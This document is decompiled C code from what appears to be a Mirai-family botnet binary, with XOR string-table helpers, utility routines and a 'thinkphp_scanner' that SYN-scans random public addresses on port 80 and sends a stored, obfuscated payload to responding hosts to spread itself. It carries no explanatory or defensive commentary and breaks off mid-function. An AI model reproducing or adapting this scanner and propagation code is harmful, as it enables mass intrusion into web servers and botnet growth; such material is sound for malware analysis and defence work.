  util_memcpy(uVar2,DAT_0001a33c + 0x1a294,6);
  *(undefined4 *)(iVar3 + 0xe0) = uVar2;
  *(undefined2 *)(iVar3 + 0xe4) = 6;
  uVar2 = malloc(0x17);
  util_memcpy(uVar2,DAT_0001a340 + 0x1a2b8,0x17);
  *(undefined4 *)(iVar3 + 0xe8) = uVar2;
  *(undefined2 *)(iVar3 + 0xec) = 0x17;
  return;
}

// ---- table_unlock_val @ 0001a344 ----

void table_unlock_val(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  
  uVar4 = *(undefined4 *)(DAT_00019dec + 0x19d64);
  iVar1 = *(int *)(DAT_00019df0 + 0x19d6c + DAT_00019df4);
  iVar5 = iVar1 + param_1 * 8;
  if (*(short *)(iVar5 + 4) == 0) {
    return;
  }
  iVar2 = 0;
  do {
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)uVar4;
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 8);
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 0x10);
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 0x18);
    iVar2 = iVar2 + 1;
  } while (iVar2 < (int)(uint)*(ushort *)(iVar5 + 4));
  return;
}

// ---- table_lock_val @ 0001a348 ----

void table_lock_val(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  
  uVar4 = *(undefined4 *)(DAT_00019dec + 0x19d64);
  iVar1 = *(int *)(DAT_00019df0 + 0x19d6c + DAT_00019df4);
  iVar5 = iVar1 + param_1 * 8;
  if (*(short *)(iVar5 + 4) == 0) {
    return;
  }
  iVar2 = 0;
  do {
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)uVar4;
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 8);
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 0x10);
    iVar3 = *(int *)(iVar1 + param_1 * 8);
    *(byte *)(iVar3 + iVar2) = *(byte *)(iVar3 + iVar2) ^ (byte)((uint)uVar4 >> 0x18);
    iVar2 = iVar2 + 1;
  } while (iVar2 < (int)(uint)*(ushort *)(iVar5 + 4));
  return;
}

// ---- table_retrieve_val @ 0001a34c ----

undefined4 table_retrieve_val(int param_1,uint *param_2)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  
  iVar3 = *(int *)(DAT_0001a374 + 0x1a360 + DAT_0001a378);
  iVar2 = DAT_0001a378;
  if (param_2 != (uint *)0x0) {
    iVar2 = iVar3 + param_1 * 8;
  }
  uVar1 = *(undefined4 *)(iVar3 + param_1 * 8);
  if (param_2 != (uint *)0x0) {
    *param_2 = (uint)*(ushort *)(iVar2 + 4);
  }
  return uVar1;
}

// ---- thinkphp_setup_connection @ 0001a37c ----

void thinkphp_setup_connection(int *param_1)

{
  int iVar1;
  uint uVar2;
  sockaddr local_28;
  
  local_28.sa_family = 0;
  local_28.sa_data[0] = '\0';
  local_28.sa_data[1] = '\0';
  local_28.sa_data[2] = '\0';
  local_28.sa_data[3] = '\0';
  local_28.sa_data[4] = '\0';
  local_28.sa_data[5] = '\0';
  local_28.sa_data[6] = '\0';
  local_28.sa_data[7] = '\0';
  local_28.sa_data[8] = '\0';
  local_28.sa_data[9] = '\0';
  local_28.sa_data[10] = '\0';
  local_28.sa_data[0xb] = '\0';
  local_28.sa_data[0xc] = '\0';
  local_28.sa_data[0xd] = '\0';
  if (*param_1 != -1) {
    close(*param_1);
  }
  iVar1 = socket(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    util_zero(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = fcntl(iVar1,3,0);
    fcntl(iVar1,4,uVar2 | 0x800);
    local_28.sa_data._2_4_ = param_1[3];
    param_1[1] = *(int *)(DAT_0001a458 + 0x1a418);
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    local_28.sa_data._0_2_ = *(ushort *)(param_1 + 4);
    local_28.sa_family = 2;
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    connect(*param_1,&local_28,0x10);
  }
  return;
}

// ---- thinkphp_scanner @ 0001a45c ----
void thinkphp_scanner(void)

{
  uint uVar1;
  uint uVar2;
  uint16_t __netshort;
  uint16_t uVar3;
  undefined2 uVar4;
  uint16_t uVar5;
  __pid_t _Var6;
  int iVar7;
  undefined4 uVar8;
  undefined4 *puVar9;
  uint uVar10;
  int *piVar11;
  ssize_t sVar12;
  uint32_t uVar13;
  int iVar14;
  uint uVar15;
  int iVar16;
  size_t __n;
  char *pcVar17;
  int *piVar18;
  int *piVar19;
  undefined4 *puVar20;
  undefined4 *puVar21;
  char *pcVar22;
  int iVar23;
  int *piVar24;
  int iVar25;
  void *pvVar26;
  int *piVar27;
  uint uVar28;
  int *piVar29;
  int local_6e0;
  uint32_t local_6bc;
  int local_6b4;
  int local_6b0 [7];
  uint auStack_694 [32];
  sockaddr local_614;
  int local_604;
  uint16_t local_600;
  uint16_t local_5fe;
  uint32_t local_5f8;
  byte local_5f3;
  
  iVar23 = DAT_0001aee8 + 0x1a478;
  local_6b4 = 0;
  _Var6 = fork();
  *(__pid_t *)(DAT_0001aeec + 0x1a48c) = _Var6;
  if (0 < _Var6 || _Var6 == -1) {
    return;
  }
  iVar7 = util_local_addr();
  piVar18 = *(int **)(iVar23 + DAT_0001aef0);
  *piVar18 = iVar7;
  rand_init();
  uVar8 = __time64(0);
  *(undefined4 *)(DAT_0001aef4 + 0x1a4e4) = uVar8;
  puVar9 = (undefined4 *)calloc(0x80,0x518);
  piVar19 = *(int **)(iVar23 + DAT_0001aef8);
  *piVar19 = (int)puVar9;
  puVar20 = puVar9;
  do {
    puVar20[2] = 0;
    puVar21 = puVar20 + 0x146;
    *puVar20 = 0xffffffff;
    puVar20 = puVar21;
  } while (puVar9 + 0xa300 != puVar21);
  piVar24 = (int *)(DAT_0001aefc + 0x1a538);
  local_6b4 = 0x80;
  iVar23 = socket(2,3,6);
  *piVar24 = iVar23;
  if (iVar23 != -1) {
    uVar10 = fcntl(iVar23,3,0);
    fcntl(iVar23,4,uVar10 | 0x800);
    local_6b4 = 1;
    iVar23 = setsockopt(*piVar24,0,3,&local_6b4,4);
    if (iVar23 == 0) {
      do {
        __netshort = rand_next();
        uVar3 = ntohs(__netshort);
        iVar23 = DAT_0001af00;
      } while (uVar3 < 0x400);
      *(undefined1 *)(DAT_0001af00 + 0x1a5dc) = 0x45;
      uVar3 = htons(0x28);
      *(uint16_t *)(iVar23 + 0x1a5de) = uVar3;
      uVar4 = rand_next();
      *(undefined2 *)(iVar23 + 0x1a5e0) = uVar4;
      *(undefined2 *)(iVar23 + 0x1a5e4) = 0x640;
      uVar3 = htons(0x50);
      *(uint16_t *)(iVar23 + 0x1a5f2) = uVar3;
      *(uint16_t *)(iVar23 + 0x1a5f0) = __netshort;
      *(byte *)(iVar23 + 0x1a5fc) = *(byte *)(iVar23 + 0x1a5fc) & 0xf | 0x50;
      piVar24 = (int *)(DAT_0001af04 + 0x1a620);
      uVar4 = rand_next();
      *(undefined2 *)(iVar23 + 0x1a5fe) = uVar4;
      *(byte *)(iVar23 + 0x1a5fd) = *(byte *)(iVar23 + 0x1a5fd) | 2;
LAB_0001a66c:
      do {
        iVar23 = DAT_0001af1c;
        iVar7 = *(int *)(DAT_0001af08 + 0x1a678);
        if (iVar7 != local_6e0) {
          local_6b4 = 0;
          do {
            local_614.sa_family = 0;
            local_614.sa_data[0] = '\0';
            local_614.sa_data[1] = '\0';
            local_614.sa_data[2] = '\0';
            local_614.sa_data[3] = '\0';
            local_614.sa_data[4] = '\0';
            local_614.sa_data[5] = '\0';
            local_614.sa_data[6] = '\0';
            local_614.sa_data[7] = '\0';
            local_614.sa_data[8] = '\0';
            local_614.sa_data[9] = '\0';
            local_614.sa_data[10] = '\0';
            local_614.sa_data[0xb] = '\0';
            local_614.sa_data[0xc] = '\0';
            local_614.sa_data[0xd] = '\0';
            uVar4 = rand_next();
            *(undefined2 *)(iVar23 + 0x1a9c0) = uVar4;
            *(int *)(iVar23 + 0x1a9c8) = *piVar18;
LAB_0001a9ec:
            do {
              do {
                while( true ) {
                  do {
                    uVar10 = rand_next();
                    uVar28 = __time64(0);
                    srand(uVar28);
                    uVar28 = uVar10 & 0xff;
                  } while (uVar28 == 0 || uVar28 == 0x7f);
                  if (uVar28 < 0x11) break;
                  if ((uVar28 != 0x38) &&
                     (uVar15 = uVar10 >> 8 & 0xff, uVar28 != 0xc0 || uVar15 != 0xa8)) {
                    if (uVar15 < 0x10 || uVar28 != 0xac) goto LAB_0001aa28;
                    if (0x1f < uVar15) {
LAB_0001ab7c:
                      if (1 < (uVar28 + 0x2a & 0xff)) goto LAB_0001aa4c;
                    }
                  }
                }
              } while ((2 < uVar28) && ((0x18408U >> uVar28 & 1) != 0));
              uVar15 = uVar10 >> 8 & 0xff;
LAB_0001aa28:
              if (uVar15 < 0x40 || uVar28 != 100) {
                if (uVar28 != 0xa9 || uVar15 != 0xff) {
                  if (uVar15 < 0x12 || uVar28 != 0xc6) {
                    if (uVar28 < 0xe0) {
                      if (0x37 < uVar28) goto LAB_0001ab7c;
                      if (uVar28 < 0x1a) {
                        if (0x10 < uVar28 - 6) break;
                        uVar28 = 0x6008c0 >> uVar28;
                      }
                      else {
                        uVar28 = 0x2000009d >> (uVar28 - 0x1a & 0xff);
                      }
                      if ((uVar28 & 1) == 0) break;
                    }
                  }
                  else if (0x13 < uVar15) break;
                }
                goto LAB_0001a9ec;
              }
            } while (uVar15 < 0x7f);
LAB_0001aa4c:
            uVar15 = uVar10 >> 8;
            iVar14 = rand();
            uVar28 = uVar10 >> 0x10;
            uVar10 = uVar10 >> 0x18;
            iVar14 = iVar14 % 3;
            if (iVar14 == 0) {
              local_6bc = htonl((uVar15 & 0xff) << 0x10 | (uVar28 & 0xff) << 8 | 0x58000000 | uVar10
                               );
            }
            else if (iVar14 == 1) {
              local_6bc = htonl((uVar15 & 0xff) << 0x10 | (uVar28 & 0xff) << 8 | 0x5f000000 | uVar10
                               );
            }
            else if (iVar14 == 2) {
              local_6bc = htonl((uVar15 & 0xff) << 0x10 | (uVar28 & 0xff) << 8 | 0x70000000 | uVar10
                               );
            }
            iVar14 = DAT_0001af20;
            pvVar26 = (void *)(DAT_0001af20 + 0x1aa94);
            *(uint32_t *)(DAT_0001af20 + 0x1aaa4) = local_6bc;
            *(undefined2 *)(iVar14 + 0x1aa9e) = 0;
            uVar4 = checksum_generic(pvVar26,0x14);
            *(undefined2 *)(iVar14 + 0x1aa9e) = uVar4;
            uVar3 = htons(0x50);
            *(uint16_t *)(iVar14 + 0x1aaaa) = uVar3;
            *(undefined4 *)(iVar14 + 0x1aaac) = *(undefined4 *)(iVar14 + 0x1aaa4);
            *(undefined2 *)(iVar14 + 0x1aab8) = 0;
            uVar3 = htons(0x14);
            uVar4 = checksum_tcpudp(pvVar26,iVar14 + 0x1aaa8,uVar3,0x14);
            iVar25 = DAT_0001af24;
            *(undefined2 *)(iVar14 + 0x1aab8) = uVar4;
            local_614.sa_data._2_4_ = *(undefined4 *)(iVar14 + 0x1aaa4);
            local_614.sa_family = 2;
            sendto(*(int *)(iVar25 + 0x1aaf4),pvVar26,0x28,0x4000,&local_614,0x10);
            local_6b4 = local_6b4 + 1;
            local_6e0 = iVar7;
          } while (local_6b4 < 0xa0);
        }
        iVar23 = DAT_0001af0c;
        piVar11 = __errno_location();
        iVar7 = 0;
        while( true ) {
          do {
            do {
              *piVar11 = 0;
              sVar12 = recvfrom(*(int *)(iVar23 + 0x1a698),&local_614,0x5ea,0x4000,(sockaddr *)0x0,
                                (socklen_t *)0x0);
              uVar3 = local_600;
              if ((sVar12 < 1) || (*piVar11 == 0xb)) goto LAB_0001a79c;
            } while (((sVar12 < 0x28) ||
                     ((((local_604 != *piVar18 || (local_614.sa_data[7] != '\x06')) ||
                       (uVar5 = htons(0x50), uVar3 != uVar5)) ||
                      ((local_5fe != __netshort || ((local_5f3 & 0x12) != 0x12)))))) ||
                    ((local_5f3 & 5) != 0));
            uVar13 = ntohl(local_5f8);
            uVar13 = htonl(uVar13 - 1);
          } while (uVar13 != local_614.sa_data._10_4_);
          if (0x7f < iVar7) break;
          iVar14 = iVar7 * 0x518 + *piVar19;
          while (*(int *)(iVar14 + 8) != 0) {
            iVar7 = iVar7 + 1;
            iVar14 = iVar14 + 0x518;
            if (iVar7 == 0x80) goto LAB_0001a79c;
          }
          *(undefined4 *)(iVar14 + 0xc) = local_614.sa_data._10_4_;
          *(uint16_t *)(iVar14 + 0x10) = local_600;
          thinkphp_setup_connection();
        }
LAB_0001a79c:
        iVar23 = DAT_0001af10;
        uVar28 = 0;
        memset(auStack_694,0,0x80);
        memset(&local_614,0,0x80);
        uVar10 = 0;
        local_6b4 = 0;
        do {
          while( true ) {
            iVar25 = local_6b4 * 0x518;
            iVar7 = *piVar19;
            iVar14 = iVar7 + iVar25;
            if (*(int *)(iVar14 + 8) != 0) break;
LAB_0001a80c:
            local_6b4 = local_6b4 + 1;
            if (0x7f < local_6b4) goto LAB_0001a894;
          }
          uVar15 = *(uint *)(iVar7 + iVar25);
          if (5 < (uint)(*(int *)(iVar23 + 0x1a7c8) - *(int *)(iVar14 + 4))) {
            close(uVar15);
            *(undefined4 *)(iVar7 + iVar25) = 0xffffffff;
            *(undefined4 *)(iVar14 + 8) = 0;
            util_zero(iVar14 + 0x18,0x100);
            goto LAB_0001a80c;
          }
          uVar1 = uVar15 >> 5;
          uVar2 = 1 << (uVar15 & 0x1f);
          if (2 < *(int *)(iVar14 + 8) - 1U) {
            if ((int)uVar10 < (int)uVar15) {
              uVar10 = uVar15;
            }
            auStack_694[uVar1] = auStack_694[uVar1] | uVar2;
            goto LAB_0001a80c;
          }
          if ((int)uVar28 < (int)uVar15) {
            uVar28 = uVar15;
          }
          local_6b4 = local_6b4 + 1;
          *(uint *)(local_614.sa_data + uVar1 * 4 + -2) =
               *(uint *)(local_614.sa_data + uVar1 * 4 + -2) | uVar2;
        } while (local_6b4 < 0x80);
LAB_0001a894:
        if ((int)uVar10 < (int)uVar28) {
          uVar10 = uVar28;
        }
        local_6b0[4] = 0;
        local_6b0[5] = 0;
        local_6b0[2] = 1;
        local_6b0[3] = 0;
        __select_time64(uVar10 + 1,auStack_694,&local_614,0,local_6b0 + 2);
        iVar23 = DAT_0001af14;
        uVar8 = __time64(0);
        *(undefined4 *)(DAT_0001af18 + 0x1a8f4) = uVar8;
        local_6b4 = 0;
        do {
          while( true ) {
            iVar7 = local_6b4 * 0x518;
            iVar14 = *piVar19;
            piVar27 = (int *)(iVar14 + iVar7);
            uVar10 = *(uint *)(iVar14 + iVar7);
            if (uVar10 != 0xffffffff) break;
LAB_0001a950:
            local_6b4 = local_6b4 + 1;
            if (0x7f < local_6b4) goto LAB_0001a66c;
          }
          if ((*(uint *)(local_614.sa_data + (uVar10 >> 5) * 4 + -2) >> (uVar10 & 0x1f) & 1) != 0) {
            iVar25 = 0;
            local_6b0[1] = 4;
            local_6b0[0] = 0;
            iVar16 = getsockopt(uVar10,1,4,local_6b0,(socklen_t *)(local_6b0 + 1));
            if (iVar16 == 0 && local_6b0[0] == 0) {
              if (piVar27[2] == 2) {
                piVar29 = piVar27 + 0x46;
                util_strcpy(piVar29,iVar23 + 0x1a8f0);
                iVar25 = *(int *)(iVar14 + iVar7);
                __n = util_strlen(piVar29);
                send(iVar25,piVar29,__n,0x4000);
                iVar25 = 3;
                util_zero(piVar29,0x400);
                util_zero(piVar27 + 6,0x100);
                close(*(int *)(iVar14 + iVar7));
                thinkphp_setup_connection(piVar27);
              }
              else {
                uVar10 = *(uint *)(iVar14 + iVar7);
                if (piVar27[2] != 3) {
                  uVar28 = auStack_694[uVar10 >> 5];
                  piVar27[2] = 2;
                  if ((uVar28 >> (uVar10 & 0x1f) & 1) != 0) goto LAB_0001ac30;
                  goto LAB_0001acc8;
                }
                close(uVar10);
                *(undefined4 *)(iVar14 + iVar7) = 0xffffffff;
                iVar25 = 0;
              }
            }
            else {
              close(*(int *)(iVar14 + iVar7));
              *(undefined4 *)(iVar14 + iVar7) = 0xffffffff;
            }
            piVar27[2] = iVar25;
            goto LAB_0001a950;
          }
          if (((auStack_694[uVar10 >> 5] >> (uVar10 & 0x1f) & 1) == 0) || (piVar27[2] == 0))
          goto LAB_0001a950;
LAB_0001ac30:
          piVar29 = piVar27 + 6;
          do {
            if (piVar27[5] == 0x100) {
              memmove(piVar29,piVar27 + 0x16,0xc0);
              piVar27[5] = 0xc0;
            }
            *piVar11 = 0;
            pvVar26 = (void *)((int)piVar29 + piVar27[5]);
            sVar12 = recv(*piVar27,pvVar26,0x100 - piVar27[5],0x4000);
            if (sVar12 < 1) {
              if (sVar12 == 0) {
                *piVar11 = 0x68;
              }
              else {
                if (sVar12 != -1) goto LAB_0001ac90;
                if (*piVar11 == 0xb) break;
              }
              if (piVar27[2] != 2) {
                close(*piVar27);
                *(undefined4 *)(iVar14 + iVar7) = 0xffffffff;
                piVar27[2] = 0;
                util_zero(piVar29,0x100);
                break;
              }
              close(*piVar27);
              thinkphp_setup_connection(piVar27);
            }
            else {
              pcVar22 = (char *)((int)pvVar26 + -1);
              pcVar17 = pcVar22 + sVar12;
              do {
                pcVar22 = pcVar22 + 1;
                if (*pcVar22 == '\0') {
                  *pcVar22 = 'A';
                }
              } while (pcVar22 != pcVar17);
LAB_0001ac90:
              piVar27[5] = piVar27[5] + sVar12;
              piVar27[1] = *piVar24;
              iVar25 = util_strlen(piVar29);
              *(undefined1 *)((int)piVar27 + iVar25 + 0x18) = 0;
            }
          } while (piVar27[2] != 0);
LAB_0001acc8:
          local_6b4 = local_6b4 + 1;
        } while (local_6b4 < 0x80);
      } while( true );
    }
    close(*piVar24);
  }
  exit(0);
}

// ---- util_strlen @ 0001af28 ----

int util_strlen(char *param_1)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  
  if (*param_1 == '\0') {
    return 0;
  }
  iVar2 = 0;
  pcVar3 = param_1 + 1;
  do {
    cVar1 = *pcVar3;
    iVar2 = iVar2 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  return iVar2;
}

// ---- util_strcmp @ 0001af50 ----

undefined4 util_strcmp(char *param_1,char *param_2)

{
  char cVar1;
  char cVar2;
  char *pcVar3;
  int iVar4;
  int iVar5;
  
  if (*param_1 == '\0') {
    iVar4 = 0;
    if (*param_2 == '\0') {
      iVar4 = 0;
      goto LAB_0001afa8;
    }
  }
  else {
    iVar4 = 0;
    pcVar3 = param_1 + 1;
    do {
      cVar1 = *pcVar3;
      iVar4 = iVar4 + 1;
      pcVar3 = pcVar3 + 1;
    } while (cVar1 != '\0');
    if (*param_2 == '\0') {
      return 0;
    }
  }
  iVar5 = 0;
  pcVar3 = param_2 + 1;
  do {
    cVar1 = *pcVar3;
    iVar5 = iVar5 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  if (iVar5 != iVar4) {
    return 0;
  }
LAB_0001afa8:
  pcVar3 = param_1;
  do {
    if (pcVar3 == param_1 + iVar4) {
      return 1;
    }
    cVar1 = *pcVar3;
    cVar2 = *param_2;
    param_2 = param_2 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 == cVar2);
  return 0;
}

// ---- util_strcpy @ 0001afe8 ----

void util_strcpy(undefined4 *param_1,char *param_2)

{
  char cVar1;
  uint uVar2;
  undefined4 *puVar3;
  uint uVar4;
  char *pcVar5;
  uint uVar6;
  char *pcVar7;
  bool bVar8;
  bool bVar9;
  
  pcVar7 = param_2 + 1;
  if (*param_2 == '\0') {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    pcVar5 = pcVar7;
    do {
      uVar6 = uVar2;
      cVar1 = *pcVar5;
      uVar2 = uVar6 + 1;
      pcVar5 = pcVar5 + 1;
    } while (cVar1 != '\0');
    uVar4 = (int)param_1 - (int)pcVar7;
    bVar9 = 1 < uVar4;
    bVar8 = uVar4 == 2;
    if (2 < uVar4) {
      bVar9 = 4 < uVar2;
      bVar8 = uVar2 == 5;
    }
    if (bVar9 && !bVar8) {
      uVar6 = uVar6 + 2;
      puVar3 = param_1;
      pcVar7 = param_2;
      do {
        pcVar5 = pcVar7 + 4;
        *puVar3 = *(undefined4 *)pcVar7;
        puVar3 = puVar3 + 1;
        pcVar7 = pcVar5;
      } while (pcVar5 != param_2 + (uVar6 & 0xfffffffc));
      uVar4 = uVar6 & 0xfffffffc;
      if (uVar6 != uVar4) {
        *(char *)((int)param_1 + uVar4) = param_2[uVar4];
        if (uVar2 != uVar4) {
          *(char *)((int)param_1 + uVar4 + 1) = param_2[uVar4 + 1];
          if (uVar2 - uVar4 != 1) {
            *(char *)((int)param_1 + uVar4 + 2) = param_2[uVar4 + 2];
          }
          return;
        }
        return;
      }
      return;
    }
  }
  pcVar5 = (char *)((int)param_1 + -1);
  while( true ) {
    pcVar5 = pcVar5 + 1;
    *pcVar5 = pcVar7[-1];
    if (pcVar7 == param_2 + uVar2 + 1) break;
    pcVar7 = pcVar7 + 1;
  }
  return;
}

// ---- util_memcpy @ 0001b0bc ----

void util_memcpy(undefined4 *param_1,undefined4 *param_2,uint param_3)

{
  undefined1 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  uint uVar5;
  uint uVar6;
  undefined4 *puVar7;
  bool bVar8;
  bool bVar9;
  undefined4 *puVar4;
  
  if (param_3 == 0) {
    return;
  }
  iVar2 = (int)param_2 + 1;
  uVar6 = (int)param_1 - iVar2;
  uVar5 = param_3 - 1;
  bVar9 = 1 < uVar6;
  bVar8 = uVar6 == 2;
  if (2 < uVar6) {
    bVar9 = 4 < uVar5;
    bVar8 = uVar5 == 5;
  }
  if (!bVar9 || bVar8) {
    puVar1 = (undefined1 *)((int)param_1 + -1);
    while( true ) {
      puVar1 = puVar1 + 1;
      *puVar1 = *(undefined1 *)(iVar2 + -1);
      if (iVar2 == (int)param_2 + param_3) break;
      iVar2 = iVar2 + 1;
    }
    return;
  }
  puVar3 = param_2;
  puVar7 = param_1;
  do {
    puVar4 = puVar3 + 1;
    *puVar7 = *puVar3;
    puVar3 = puVar4;
    puVar7 = puVar7 + 1;
  } while (puVar4 != (undefined4 *)((param_3 & 0xfffffffc) + (int)param_2));
  uVar6 = param_3 & 0xfffffffc;
  if (param_3 != uVar6) {
    *(undefined1 *)((int)param_1 + uVar6) = *(undefined1 *)((int)param_2 + uVar6);
    if (uVar5 != uVar6) {
      *(undefined1 *)((int)param_1 + uVar6 + 1) = *(undefined1 *)((int)param_2 + uVar6 + 1);
      if (uVar5 - uVar6 != 1) {
        *(undefined1 *)((int)param_1 + uVar6 + 2) = *(undefined1 *)((int)param_2 + uVar6 + 2);
      }
      return;
    }
    return;
  }
  return;
}

// ---- util_zero @ 0001b160 ----

void util_zero(void *param_1,size_t param_2)

{
  if (param_2 == 0) {
    return;
  }
  memset(param_1,0,param_2);
  return;
}

// ---- util_atoi @ 0001b170 ----

uint util_atoi(byte *param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  byte *pbVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  undefined8 uVar9;
  
  do {
    while( true ) {
      pbVar5 = param_1;
      param_1 = pbVar5 + 1;
      uVar4 = (uint)*pbVar5;
      if (10 < uVar4) break;
      if (uVar4 < 9) {
        uVar6 = 0x7fffffff;
        bVar1 = false;
        goto LAB_0001b1a0;
      }
    }
  } while (uVar4 == 0x20);
  if (uVar4 == 0x2d) {
    uVar6 = 0x80000000;
    uVar4 = (uint)pbVar5[1];
    param_1 = pbVar5 + 2;
    bVar1 = true;
  }
  else {
    uVar6 = 0x7fffffff;
    if (uVar4 == 0x2b) {
      param_1 = pbVar5 + 2;
      uVar4 = (uint)pbVar5[1];
    }
    bVar1 = false;
  }
LAB_0001b1a0:
  uVar9 = __aeabi_uidivmod(uVar6,param_2);
  iVar7 = 0;
  uVar8 = 0;
  do {
    uVar2 = uVar4 - 0x30;
    if (9 < uVar2) {
      if (0x19 < (uVar4 & 0xffffffdf) - 0x41) {
LAB_0001b264:
        if ((iVar7 != -1) && (uVar6 = uVar8, bVar1)) {
          uVar6 = -uVar8;
        }
        return uVar6;
      }
      if ((uVar4 - 0x41 & 0xff) < 0x1a) {
        iVar3 = 0x37;
      }
      else {
        iVar3 = 0x57;
      }
      uVar2 = uVar4 - iVar3;
    }
    if (param_2 <= (int)uVar2) goto LAB_0001b264;
    if (((uint)uVar9 < uVar8 || iVar7 < 0) ||
       ((int)((ulonglong)uVar9 >> 0x20) < (int)uVar2 && uVar8 == (uint)uVar9)) {
      iVar7 = -1;
    }
    else {
      uVar8 = uVar8 * param_2 + uVar2;
      iVar7 = 1;
    }
    uVar4 = (uint)*param_1;
    param_1 = param_1 + 1;
  } while( true );
}

// ---- util_itoa @ 0001b2a4 ----

undefined2 * util_itoa(uint param_1,uint param_2,undefined2 *param_3)

{
  bool bVar1;
  char *__src;
  uint uVar2;
  char *pcVar3;
  uint uVar4;
  int iVar5;
  undefined1 *puVar6;
  int iVar7;
  longlong lVar8;
  char acStack_45 [33];
  undefined1 auStack_24 [8];
  
  if (param_3 == (undefined2 *)0x0) {
    return (undefined2 *)0x0;
  }
  if (param_1 == 0) {
    *param_3 = 0x30;
    return param_3;
  }
  uVar4 = param_1 >> 0x1f;
  if (param_2 != 10) {
    uVar4 = 0;
  }
  if (uVar4 != 0) {
    param_1 = -param_1;
  }
  auStack_24[1] = 0;
  if (uVar4 != 0) {
    uVar4 = 1;
  }
  puVar6 = auStack_24;
  iVar5 = 0x20;
  do {
    iVar7 = iVar5;
    lVar8 = __aeabi_uidivmod(param_1,param_2);
    iVar5 = (int)((ulonglong)lVar8 >> 0x20);
    uVar2 = iVar5 + 0x37;
    if (lVar8 < 0xa00000000) {
      uVar2 = iVar5 + 0x30;
    }
    *puVar6 = (char)uVar2;
    bVar1 = param_2 <= param_1;
    param_1 = (uint)lVar8;
    puVar6 = puVar6 + -1;
    iVar5 = iVar7 + -1;
  } while (bVar1);
  if (uVar4 == 0) {
    __src = acStack_45 + iVar7 + 1;
    if ((uVar2 & 0xff) == 0) {
      iVar5 = 0;
      goto LAB_0001b360;
    }
  }
  else {
    __src = acStack_45 + iVar7;
    acStack_45[iVar7] = '-';
  }
  iVar5 = 0;
  pcVar3 = __src;
  do {
    pcVar3 = pcVar3 + 1;
    iVar5 = iVar5 + 1;
  } while (*pcVar3 != '\0');
LAB_0001b360:
  memcpy(param_3,__src,iVar5 + 1);
  return param_3;
}

// ---- util_memsearch @ 0001b3a4 ----

char * util_memsearch(int param_1,int param_2,int param_3,int param_4)

{
  char *pcVar1;
  char *pcVar2;
  int iVar3;
  
  if ((param_4 <= param_2) && (0 < param_2)) {
    iVar3 = 0;
    pcVar1 = (char *)(param_1 + -1);
    do {
      pcVar2 = pcVar1 + 1;
      if (*pcVar2 == *(char *)(param_3 + iVar3)) {
        iVar3 = iVar3 + 1;
        if (param_4 == iVar3) {
          return pcVar1 + (2 - param_1);
        }
      }
      else {
        iVar3 = 0;
      }
      pcVar1 = pcVar2;
    } while (pcVar2 != (char *)(param_1 + -1) + param_2);
    return (char *)0xffffffff;
  }
  return (char *)0xffffffff;
}

// ---- util_stristr @ 0001b410 ----

int util_stristr(byte *param_1,int param_2,byte *param_3)

{
  byte bVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  byte *pbVar5;
  uint uVar6;
  byte *pbVar7;
  
  uVar3 = (uint)*param_3;
  if (uVar3 == 0) {
    iVar4 = 0;
  }
  else {
    iVar4 = 0;
    pbVar5 = param_3 + 1;
    do {
      bVar1 = *pbVar5;
      iVar4 = iVar4 + 1;
      pbVar5 = pbVar5 + 1;
    } while (bVar1 != 0);
  }
  if (0 < param_2) {
    iVar2 = 0;
    pbVar5 = param_1;
    while( true ) {
      pbVar7 = pbVar5 + 1;
      uVar6 = (uint)*pbVar5;
      if (uVar6 - 0x41 < 0x1a) {
        uVar6 = uVar6 | 0x60;
      }
      if (uVar3 - 0x41 < 0x1a) {
        uVar3 = uVar3 | 0x60;
      }
      if (uVar6 == uVar3) {
        iVar2 = iVar2 + 1;
        if (iVar2 == iVar4) {
          return (int)pbVar7 - (int)param_1;
        }
      }
      else {
        iVar2 = 0;
      }
      if (pbVar7 == param_1 + param_2) break;
      uVar3 = (uint)param_3[iVar2];
      pbVar5 = pbVar7;
    }
  }
  return -1;
}

// ---- util_local_addr @ 0001b4a8 ----

uint32_t util_local_addr(void)

{
  int *piVar1;
  int __fd;
  socklen_t local_24;
  sockaddr local_20;
  
  local_24 = 0x10;
  piVar1 = __errno_location();
  *piVar1 = 0;
  __fd = socket(2,2,0);
  if (__fd == -1) {
    local_20.sa_data._2_4_ = 0;
  }
  else {
    local_20.sa_family = 2;
    local_20.sa_data._2_4_ = htonl(0x8080808);
